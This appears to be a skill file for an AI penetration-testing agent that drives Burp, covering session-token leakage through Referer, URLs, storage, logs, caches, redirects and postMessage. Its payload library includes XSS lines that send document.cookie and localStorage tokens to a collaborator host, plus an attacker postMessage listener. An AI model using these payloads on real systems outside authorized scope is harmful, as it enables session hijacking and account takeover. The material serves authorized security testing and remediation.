---
skill: session-token-leakage
name: Session Token Leakage Testing
version: 1.0.0
category: session
severity: high
owasp: [A07:2021, A01:2021]
cwe: [CWE-200, CWE-598, CWE-532]
tags: [vapt, session, leakage, referer, xss, logs]
mcp_tools: [send_http1_request, get_proxy_history, get_sitemap, send_burp_collaborator, get_burp_collaborator_interactions]
inputs: [target, endpoints, test_user, session_cookie_name]
outputs: [findings.json, poc/, evidence/]
---

# Session Token Leakage

## Purpose
Detect leakage of session tokens via Referer, URL, logs, client-side
storage, third-party scripts, browser history, error pages, and XSS.

## When to Use
- Any session cookie or token.
- Any page with external resources (analytics, fonts, CDNs).
- Any redirect / login flow.
- Any URL that may contain session tokens (URL rewriting).
- Any page with `Referrer-Policy: unsafe-url` or absent.
- Any page that logs user input.
- Any page with XSS (see `10`/`11`/`12`).

## Preconditions & Signals
- Session cookie visible to JS (`HttpOnly` absent).
- Session token in URL (`;jsessionid=`).
- Session token in `localStorage` / `sessionStorage`.
- `Referrer-Policy` weak or absent.
- External resources on authenticated page.
- Verbose error pages with stack traces.
- Log viewer rendering raw log lines.
- XSS present.

## Agent Workflow
1. **Identify session artifacts** — cookies, tokens, storage keys, URL
   params.
2. **Check Referer leakage**:
   - Load authenticated page.
   - Browse to external resource.
   - Inspect `Referer` header sent.
   - Does it contain session token (URL)?
3. **Check URL token**:
   - Is session token in URL (`;jsessionid=`, `?session=`, etc.)?
   - Does it appear in browser history, copy-paste?
4. **Check browser storage**:
   - `localStorage`, `sessionStorage`, `IndexedDB` — via Playwright /
     browser DevTools.
   - Does it contain session token?
   - XSS exfil risk.
5. **Check logs**:
   - Trigger error with token in request (e.g., URL param).
   - Check error page response — does it echo token?
   - Check log viewer — does it render token?
6. **Check third-party**:
   - Analytics scripts — do they receive URL with token?
   - Fonts, CDNs — Referer with token?
7. **Check XSS exfil chain**:
   - If XSS exists (see `10`/`11`/`12`) and token is not `HttpOnly`,
     XSS can `document.cookie` / `localStorage.getItem`.
8. **Check cache**:
   - Authenticated pages cached? (`Cache-Control: no-store` absent.)
   - Shared proxy / CDN cache?
9. **Check redirects**:
   - Redirect endpoint with token in URL.
   - `Location: https://external?token=...`
10. **Check `window.name`**:
    - Token in `window.name` persists across navigation.
11. **Check `postMessage`**:
    - Cross-origin `postMessage` leaking token.
12. **Check browser extensions / devtools**:
    - Token in console, network tab (expected — not a leak).
13. **Confirm** — token visible in leakage channel.
14. **Evidence** — request/response, browser screenshot, Referer header
    with token, storage dump.

## Payload Library

**Referer leak probes**
```
Authenticated page loads:
  https://analytics.example.com/script.js
  https://fonts.example.com/font.woff2
  https://cdn.example.com/img.png
Check Referer header on those requests.
```

**Referrer-Policy checks**
```
Referrer-Policy: no-referrer                      (good)
Referrer-Policy: strict-origin                    (good for path/query)
Referrer-Policy: strict-origin-when-cross-origin  (good for cross-origin)
Referrer-Policy: same-origin                      (leaks to same-origin)
Referrer-Policy: origin-when-cross-origin         (leaks path to same-origin)
Referrer-Policy: unsafe-url                       (leaks full URL everywhere)
Referrer-Policy: (absent)                         (browser default: usually strict-origin-when-cross-origin — safe)
```

**URL token probes**
```
https://target/;jsessionid=SESSION
https://target/app?session=SESSION
https://target/app?token=SESSION
https://target/app#token=SESSION
```

**Browser storage dump (Playwright/Puppeteer)**
```javascript
await page.evaluate(() => ({
  cookies: document.cookie,
  localStorage: {...localStorage},
  sessionStorage: {...sessionStorage}
}));
```

**Log leakage probe**
```http
GET /api/users?token=<SESSION> HTTP/1.1
```
Then check:
- Response (error page echo)
- Log viewer (if authorized)
- Server-side logs (if accessible)

**Error page echo**
```http
GET /api/users/<invalid-id>?token=<SESSION> HTTP/1.1
```
Check response for token.

**Redirect leak**
```
GET /redirect?next=https://evil.example&token=<SESSION>
```
Check if `Location` reflects token to external.

**Cache leak**
```http
GET /api/me HTTP/1.1
Cookie: session=<SESSION>
```
Check `Cache-Control: no-store` / `Cache-Control: private`.

**Third-party leak**
```
Authenticated page loads:
  <script src="https://analytics.example.com/tag.js"></script>
```
Check if the script reads `location.href` (which includes token if URL-based)
and sends it to analytics.

**XSS + non-HttpOnly cookie**
```javascript
// In XSS payload
fetch('https://COLLAB/?c=' + btoa(document.cookie));
```
If session cookie lacks `HttpOnly`, XSS can steal it.

**XSS + localStorage**
```javascript
fetch('https://COLLAB/?c=' + btoa(localStorage.getItem('session')));
```

**window.name leak**
```
1. Attacker sets window.name = 'session=<value>'
2. Navigate to target
3. Target reads window.name → sees token
4. Or: target sets window.name → attacker navigates back → reads
```

**postMessage leak**
```javascript
// Attacker page
window.addEventListener('message', e => {
  if (e.origin === 'https://target') {
    fetch('https://COLLAB/?m=' + btoa(JSON.stringify(e.data)));
  }
});
// Target page
window.opener.postMessage({session: '...'}, '*');
```

**Browser history**
```
1. Visit URL with token.
2. Navigate elsewhere.
3. Browser history shows URL with token.
4. Local access reads history.
```

**Autofill leak**
```
If password manager autofills session token field, XSS can read it.
```

**Referrer-Policy bypass**
```
<meta name="referrer" content="unsafe-url">
<meta name="referrer" content="origin">
```

**Cache-key bypass**
```
GET /api/me HTTP/1.1
Cookie: session=<SESSION>
```
Check response for `Cache-Control`. If `public` or absent, cached
response may be served to another user.

## Detection & Validation
| Signal | Meaning |
|---|---|
| Referer contains token | Referer leakage confirmed |
| Token in localStorage/sessionStorage | XSS exfil risk |
| Token in URL | URL leakage (history, Referer, logs) |
| Token in error page | Error response leakage |
| Token in logs | Log leakage |
| Token in cache | Cache leakage |
| Token in third-party request | Third-party leakage |
| `HttpOnly` absent + XSS | XSS session theft confirmed |
| `Referrer-Policy: unsafe-url` | Weak config |
| `Cache-Control` absent on auth page | Cache risk |

## False Positives
- Referer trimmed by browser (default policy).
- Token in URL but short-lived (5 min) — mitigated.
- `HttpOnly` present — JS can't read cookie (XSS can still perform
  actions via CSRF).
- Storage key empty.
- Error page escapes token.
- Log viewer escapes token.
- `Referrer-Policy: strict-origin-when-cross-origin` (default) — safe
  for cross-origin.
- WAF blocks.

## Burp MCP Hooks
- `get_proxy_history` to capture authenticated pages and outbound
  requests (Referer, third-party).
- `send_http1_request` for each probe.
- `send_burp_collaborator` for OOB (Referer to collaborator, XSS
  exfil to collaborator, postMessage to collaborator).
- `get_burp_collaborator_interactions` to confirm leakage.
- `set_active_editor_contents` for Repeater.

## Reporting
Leakage channel (Referer / URL / storage / logs / XSS), token, evidence
(raw request with Referer, browser storage dump, callback log),
impact (session hijack), CVSS.

## Remediation
- `HttpOnly` on session cookie (prevents JS read).
- `Secure` on session cookie (prevents HTTP interception).
- `SameSite=Lax`/`Strict` (reduces cross-origin leakage).
- `Referrer-Policy: strict-origin-when-cross-origin` (default; do not
  use `unsafe-url`).
- Do not put session in URL (disable URL rewriting).
- Do not store session in localStorage (use HttpOnly cookie).
- Do not log session tokens.
- `Cache-Control: no-store` on authenticated pages.
- CSP to mitigate XSS.
- Do not send token to third-party.
- Sanitise error responses.
- Do not expose `window.name` / `postMessage` with token.
- Short session lifetime to reduce leak window.

## Safety & Rules
- Authorized scope only.
- Use test accounts.
- Do not exfiltrate real session tokens.
- Use canary tokens for proof.
- Stop at proof.
- Clean up.
- Log every request.

## References
- OWASP ASVS V3.2
- CWE-200 / CWE-598 / CWE-532
- OWASP: "Session Management Cheat Sheet"
- "Session token leakage" research